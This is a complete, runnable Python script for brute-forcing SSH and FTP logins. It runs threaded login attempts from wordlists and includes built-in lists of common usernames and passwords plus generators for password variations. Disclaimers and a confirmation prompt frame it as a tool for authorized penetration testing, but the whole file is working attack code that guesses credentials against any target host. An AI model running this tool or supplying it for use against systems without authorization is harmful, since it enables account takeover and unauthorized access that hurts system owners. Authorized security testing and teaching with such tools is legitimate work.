#!/usr/bin/env python3
"""
SSH/FTP Brute Force Tool
Educational cybersecurity tool for penetration testing
Author: GPeral Developer
Version: 1.0

DISCLAIMER: This tool is for educational and authorized testing purposes only.
Only use against systems you own or have explicit permission to test.
"""

import paramiko
import ftplib
import threading
import argparse
import sys
import time
from itertools import product
import string
import random

class BruteForcer:
    def __init__(self, target, port, service, threads=10, delay=0.5):
        self.target = target
        self.port = port
        self.service = service.lower()
        self.threads = threads
        self.delay = delay
        self.found = False
        self.attempts = 0
        self.lock = threading.Lock()
        
    def try_ssh_login(self, username, password):
        """Attempt SSH login"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(
                hostname=self.target,
                port=self.port,
                username=username,
                password=password,
                timeout=5,
                banner_timeout=5
            )
            ssh.close()
            return True
        except paramiko.AuthenticationException:
            return False
        except Exception as e:
            return False
    
    def try_ftp_login(self, username, password):
        """Attempt FTP login"""
        try:
            ftp = ftplib.FTP()
            ftp.connect(self.target, self.port, timeout=5)
            ftp.login(username, password)
            ftp.quit()
            return True
        except ftplib.error_perm:
            return False
        except Exception as e:
            return False
    
    def attempt_login(self, username, password):
        """Attempt login based on service type"""
        if self.found:
            return
        
        with self.lock:
            self.attempts += 1
            print(f"[{self.attempts:04d}] Trying {username}:{password}")
        
        success = False
        if self.service == 'ssh':
            success = self.try_ssh_login(username, password)
        elif self.service == 'ftp':
            success = self.try_ftp_login(username, password)
        
        if success:
            with self.lock:
                if not self.found:
                    self.found = True
                    print(f"\n[+] SUCCESS! Found credentials: {username}:{password}")
                    print(f"[+] Service: {self.service.upper()} on {self.target}:{self.port}")
        
        # Add delay to avoid overwhelming the target
        time.sleep(self.delay)
    
    def brute_force_wordlist(self, userlist, passlist):
        """Brute force using wordlists"""
        print(f"\n[*] Starting {self.service.upper()} brute force attack")
        print(f"[*] Target: {self.target}:{self.port}")
        print(f"[*] Users: {len(userlist)}, Passwords: {len(passlist)}")
        print(f"[*] Total combinations: {len(userlist) * len(passlist)}")
        print(f"[*] Threads: {self.threads}, Delay: {self.delay}s")
        print("-" * 60)
        
        threads = []
        
        for username in userlist:
            if self.found:
                break
                
            for password in passlist:
                if self.found:
                    break
                
                # Limit concurrent threads
                while len(threads) >= self.threads:
                    for t in threads[:]:
                        if not t.is_alive():
                            threads.remove(t)
                    time.sleep(0.1)
                
                thread = threading.Thread(
                    target=self.attempt_login,
                    args=(username.strip(), password.strip())
                )
                thread.daemon = True
                thread.start()
                threads.append(thread)
        
        # Wait for all threads to complete
        for thread in threads:
            thread.join()
        
        if not self.found:
            print(f"\n[-] Brute force completed. No valid credentials found.")
            print(f"[*] Total attempts: {self.attempts}")
        
        return self.found

class PasswordGenerator:
    @staticmethod
    def generate_common_passwords():
        """Generate common password patterns"""
        common = [
            "123456", "password", "123456789", "12345678", "12345",
            "1234567", "admin", "123123", "qwerty", "abc123",
            "letmein", "monkey", "dragon", "111111", "baseball",
            "iloveyou", "trustno1", "1234567890", "sunshine", "master",
            "welcome", "shadow", "ashley", "football", "jesus",
            "michael", "ninja", "mustang", "password1"
        ]
        
        # Add variations
        variations = []
        for pwd in common:
            variations.extend([
                pwd,
                pwd.capitalize(),
                pwd.upper(),
                pwd + "!",
                pwd + "123",
                pwd + "2024",
                "!" + pwd
            ])
        
        return list(set(variations))
    
    @staticmethod
    def generate_user_based_passwords(username):
        """Generate passwords based on username"""
        passwords = []
        base_patterns = [
            username,
            username + "123",
            username + "1",
            username + "2024",
            username + "!",
            "123" + username,
            username[::-1],  # reversed
        ]
        
        for pattern in base_patterns:
            passwords.extend([
                pattern,
                pattern.capitalize(),
                pattern.upper(),
                pattern.lower()
            ])
        
        return list(set(passwords))

def load_wordlist(filename):
    """Load wordlist from file"""
    try:
        with open(filename, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Error: Wordlist file '{filename}' not found")
        return []
    except Exception as e:
        print(f"[!] Error reading wordlist: {e}")
        return []

def create_default_wordlists():
    """Create default wordlists if not provided"""
    default_users = [
        "admin", "administrator", "root", "user", "test", "guest",
        "oracle", "postgres", "mysql", "ubuntu", "centos", "redhat",
        "ftp", "www", "web", "mail", "email", "demo", "service",
        "backup", "temp", "public", "anonymous"
    ]
    
    generator = PasswordGenerator()
    default_passwords = generator.generate_common_passwords()
    
    return default_users, default_passwords

def check_service(target, port, service):
    """Check if the target service is accessible"""
    import socket
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        result = sock.connect_ex((target, port))
        sock.close()
        
        if result == 0:
            print(f"[+] {service.upper()} service is accessible on {target}:{port}")
            return True
        else:
            print(f"[-] {service.upper()} service is not accessible on {target}:{port}")
            return False
    except Exception as e:
        print(f"[!] Error checking service: {e}")
        return False

def main():
    parser = argparse.ArgumentParser(
        description="SSH/FTP Brute Force Tool for Penetration Testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python brute_forcer.py -t 192.168.1.100 -s ssh
  python brute_forcer.py -t 10.0.0.1 -s ftp -p 21 -U users.txt -P passwords.txt
  python brute_forcer.py -t example.com -s ssh -u admin -P common_passwords.txt
  
WARNING: Only use this tool on systems you own or have explicit permission to test!
        """
    )
    
    parser.add_argument('-t', '--target', required=True,
                       help='Target IP address or hostname')
    parser.add_argument('-s', '--service', required=True, choices=['ssh', 'ftp'],
                       help='Service to attack (ssh or ftp)')
    parser.add_argument('-p', '--port', type=int,
                       help='Target port (default: 22 for SSH, 21 for FTP)')
    parser.add_argument('-u', '--username',
                       help='Single username to test')
    parser.add_argument('-U', '--userlist',
                       help='File containing usernames')
    parser.add_argument('-P', '--passwordlist',
                       help='File containing passwords')
    parser.add_argument('-T', '--threads', type=int, default=10,
                       help='Number of threads (default: 10)')
    parser.add_argument('-d', '--delay', type=float, default=0.5,
                       help='Delay between attempts in seconds (default: 0.5)')
    parser.add_argument('--user-pass',
                       help='Generate passwords based on username patterns')
    
    args = parser.parse_args()
    
    # Set default ports
    if not args.port:
        args.port = 22 if args.service == 'ssh' else 21
    
    # Check if service is accessible
    if not check_service(args.target, args.port, args.service):
        response = input("Service may not be accessible. Continue anyway? (y/N): ")
        if response.lower() != 'y':
            sys.exit(1)
    
    # Prepare usernames
    if args.username:
        userlist = [args.username]
    elif args.userlist:
        userlist = load_wordlist(args.userlist)
        if not userlist:
            sys.exit(1)
    else:
        print("[*] No userlist provided, using default usernames")
        userlist, _ = create_default_wordlists()
    
    # Prepare passwords
    if args.passwordlist:
        passlist = load_wordlist(args.passwordlist)
        if not passlist:
            sys.exit(1)
    elif args.user_pass and args.username:
        generator = PasswordGenerator()
        passlist = generator.generate_user_based_passwords(args.username)
        print(f"[*] Generated {len(passlist)} username-based passwords")
    else:
        print("[*] No password list provided, using common passwords")
        _, passlist = create_default_wordlists()
    
    print(f"\n[*] Loaded {len(userlist)} usernames and {len(passlist)} passwords")
    
    # Confirm before starting
    print(f"\n[!] WARNING: You are about to perform brute force attack on {args.target}:{args.port}")
    print("[!] Make sure you have permission to test this target!")
    response = input("Continue? (y/N): ")
    if response.lower() != 'y':
        print("Aborted.")
        sys.exit(0)
    
    # Start brute force
    bruter = BruteForcer(args.target, args.port, args.service, args.threads, args.delay)
    
    try:
        start_time = time.time()
        success = bruter.brute_force_wordlist(userlist, passlist)
        end_time = time.time()
        
        print(f"\n[*] Attack completed in {end_time - start_time:.2f} seconds")
        
        if success:
            print("[+] Credentials found! Check output above.")
        else:
            print("[-] No valid credentials found.")
            
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
    except Exception as e:
        print(f"\n[!] An error occurred: {e}")

if __name__ == "__main__":
    main()